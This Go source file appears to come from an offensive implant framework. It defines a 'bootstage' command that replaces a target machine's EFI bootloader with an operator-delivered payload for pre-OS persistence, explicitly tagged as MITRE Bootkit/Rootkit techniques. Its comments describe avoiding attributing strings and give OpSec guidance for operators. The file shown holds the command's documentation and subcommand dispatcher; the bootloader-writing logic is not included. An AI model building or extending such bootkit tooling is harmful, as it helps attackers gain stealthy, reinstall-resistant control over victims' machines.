package command

import (
	"context"
	"fmt"
	"strings"
)

// BootstageCommand stages an operator-supplied, signed bootloader payload onto
// the target's EFI System Partition (ESP) — a pre-OS-boot persistence primitive
// (MITRE T1542.003 Bootkit; the delivered payload typically chains T1014
// Rootkit). It performs a GENERIC bootloader swap: back up the current
// bootloader, drop the operator payload in its place, and offer a clean
// restore.
//
// The rascal is deliberately PAYLOAD-AGNOSTIC — it neither builds nor
// understands the payload. The payload is delivered + signature-verified through
// the existing in-memory bof cache (operator: `bof-preload <b64>` / armory →
// cache id), and bootstage only moves those bytes on the ESP. Consequently the
// binary carries NO payload-specific or attributing strings; only real,
// innocuous system paths (grubx64.efi, /boot/efi) appear.
//
// HONESTY / OpSec (this primitive is intentionally loud — read before use):
//   - Disk-persistent → contradicts P4 (ephemeral-by-default). Explicit opt-in.
//   - The rascal only STAGES the bytes. "Does it actually boot and load the
//     payload?" is UNVERIFIED here — validate on your own hardware / OVMF.
//   - Secure Boot: an unsigned payload will NOT boot under Secure Boot (brick
//     risk). `deploy` is default-DENY when Secure Boot is enabled unless
//     --allow-secureboot is passed (P5 blast-radius latch, not a mere warning).
//   - An existing backup is NEVER overwritten without --force (protects the
//     real original from a second run).
//   - No efibootmgr / NVRAM BootOrder changes (v1): relies on overwriting the
//     default bootloader path. Backup-export to the operator is not implemented.
//   - Linux / UEFI / root only; everything else fails honestly.
type BootstageCommand struct{}

// NewBootstageCommand constructs the ESP bootloader-staging command.
func NewBootstageCommand() *BootstageCommand { return &BootstageCommand{} }

func (c *BootstageCommand) Name() string { return "bootstage" }

func (c *BootstageCommand) Description() string {
	return "Stage a signed bootloader payload on the ESP (pre-OS-boot persistence, T1542.003) — status|deploy|restore"
}

// Execute parses the sub-op and dispatches to the platform worker. The real
// logic lives in bootstage_linux.go; every other OS gets an honest stub
// (bootstage_other.go). Arg shape:
//
//	bootstage status  [--target <path>]
//	bootstage deploy  --cache-id <id> [--target <path>] [--backup <path>]
//	                  [--extra <cacheid>:<esp-path> ...] [--scope <csv>]
//	                  [--allow-secureboot] [--force] [--dry-run]
//	bootstage restore [--target <path>] [--backup <path>] [--scope <csv>] [--dry-run]
func (c *BootstageCommand) Execute(ctx context.Context, rawArgs string) (string, error) {
	parts := strings.Fields(strings.TrimSpace(rawArgs))
	if len(parts) == 0 {
		return "usage: bootstage status|deploy|restore [flags]", nil
	}
	sub := parts[0]
	rest := parts[1:]
	switch sub {
	case "status":
		return bootstageStatus(rest)
	case "deploy":
		return bootstageDeploy(rest)
	case "restore":
		return bootstageRestore(rest)
	default:
		return "", fmt.Errorf("bootstage: unknown subcommand %q (want status|deploy|restore)", sub)
	}
}
